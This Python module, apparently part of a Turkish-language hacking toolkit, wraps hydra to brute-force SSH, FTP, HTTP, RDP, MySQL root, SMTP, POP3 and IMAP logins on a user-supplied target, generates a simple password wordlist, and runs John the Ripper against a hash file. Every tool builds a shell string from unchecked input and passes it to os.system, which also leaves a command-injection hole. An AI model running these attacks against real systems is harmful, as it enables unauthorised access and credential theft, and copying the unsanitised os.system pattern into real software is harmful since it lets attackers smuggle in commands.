import os
from config import R, G, Y, B, M, C, W, X, seperator

class BruteForceTools:
    
    @staticmethod
    def tool_31_ssh_brute():
        seperator("TOOL 31: SSH BRUTE FORCE")
        target = input(f"{W}Hedef IP: {X}").strip()
        username = input(f"{W}Kullanici adi: {X}").strip()
        wordlist = input(f"{W}Wordlist yolu: {X}").strip()
        print(f"\n{Y}[*] SSH brute force basliyor...{X}\n")
        cmd = f"hydra -l {username} -P {wordlist} ssh://{target} -t 4"
        os.system(cmd)
    
    @staticmethod
    def tool_32_ftp_brute():
        seperator("TOOL 32: FTP BRUTE FORCE")
        target = input(f"{W}Hedef IP: {X}").strip()
        wordlist = input(f"{W}Wordlist yolu: {X}").strip()
        print(f"\n{Y}[*] FTP brute force basliyor...{X}\n")
        cmd = f"hydra -L /usr/share/wordlists/metasploit/common_users.txt -P {wordlist} ftp://{target}"
        os.system(cmd)
    
    @staticmethod
    def tool_33_http_brute():
        seperator("TOOL 33: HTTP BRUTE FORCE")
        url = input(f"{W}Hedef URL: {X}").strip()
        wordlist = input(f"{W}Wordlist yolu: {X}").strip()
        print(f"\n{Y}[*] HTTP brute force basliyor...{X}\n")
        cmd = f"hydra -L usernames.txt -P {wordlist} {url} -t 4"
        os.system(cmd)
    
    @staticmethod
    def tool_34_rdp_brute():
        seperator("TOOL 34: RDP BRUTE FORCE")
        target = input(f"{W}Hedef IP: {X}").strip()
        wordlist = input(f"{W}Wordlist yolu: {X}").strip()
        print(f"\n{Y}[*] RDP brute force basliyor...{X}\n")
        cmd = f"hydra -L usernames.txt -P {wordlist} rdp://{target}"
        os.system(cmd)
    
    @staticmethod
    def tool_35_mysql_brute():
        seperator("TOOL 35: MYSQL BRUTE FORCE")
        target = input(f"{W}Hedef IP: {X}").strip()
        wordlist = input(f"{W}Wordlist yolu: {X}").strip()
        print(f"\n{Y}[*] MySQL brute force basliyor...{X}\n")
        cmd = f"hydra -l root -P {wordlist} mysql://{target}"
        os.system(cmd)
    
    @staticmethod
    def tool_36_smtp_brute():
        seperator("TOOL 36: SMTP BRUTE FORCE")
        target = input(f"{W}Hedef IP: {X}").strip()
        wordlist = input(f"{W}Wordlist yolu: {X}").strip()
        print(f"\n{Y}[*] SMTP brute force basliyor...{X}\n")
        cmd = f"hydra -L usernames.txt -P {wordlist} smtp://{target}"
        os.system(cmd)
    
    @staticmethod
    def tool_37_pop3_brute():
        seperator("TOOL 37: POP3 BRUTE FORCE")
        target = input(f"{W}Hedef IP: {X}").strip()
        wordlist = input(f"{W}Wordlist yolu: {X}").strip()
        print(f"\n{Y}[*] POP3 brute force basliyor...{X}\n")
        cmd = f"hydra -L usernames.txt -P {wordlist} pop3://{target}"
        os.system(cmd)
    
    @staticmethod
    def tool_38_imap_brute():
        seperator("TOOL 38: IMAP BRUTE FORCE")
        target = input(f"{W}Hedef IP: {X}").strip()
        wordlist = input(f"{W}Wordlist yolu: {X}").strip()
        print(f"\n{Y}[*] IMAP brute force basliyor...{X}\n")
        cmd = f"hydra -L usernames.txt -P {wordlist} imap://{target}"
        os.system(cmd)
    
    @staticmethod
    def tool_39_wordlist_generator():
        seperator("TOOL 39: WORDLIST OLUSTURUCU")
        base = input(f"{W}Temel kelime: {X}").strip()
        wordlist = [base, base.upper(), base.capitalize()]
        for i in range(2030):
            wordlist.append(f"{base}{i}")
            wordlist.append(f"{i}{base}")
        filename = f"wordlist_{base}.txt"
        with open(filename, 'w') as f:
            f.write('\n'.join(wordlist))
        print(f"\n{G}[+] Wordlist olusturuldu: {filename}{X}")
        print(f"{C}Toplam kelime: {len(wordlist)}{X}")
    
    @staticmethod
    def tool_40_john_cracker():
        seperator("TOOL 40: JOHN THE RIPPER CRACK")
        hashfile = input(f"{W}Hash dosya yolu: {X}").strip()
        wordlist = input(f"{W}Wordlist yolu: {X}").strip()
        print(f"\n{Y}[*] John cracking basliyor...{X}\n")
        cmd = f"john --wordlist={wordlist} {hashfile}"
        os.system(cmd)
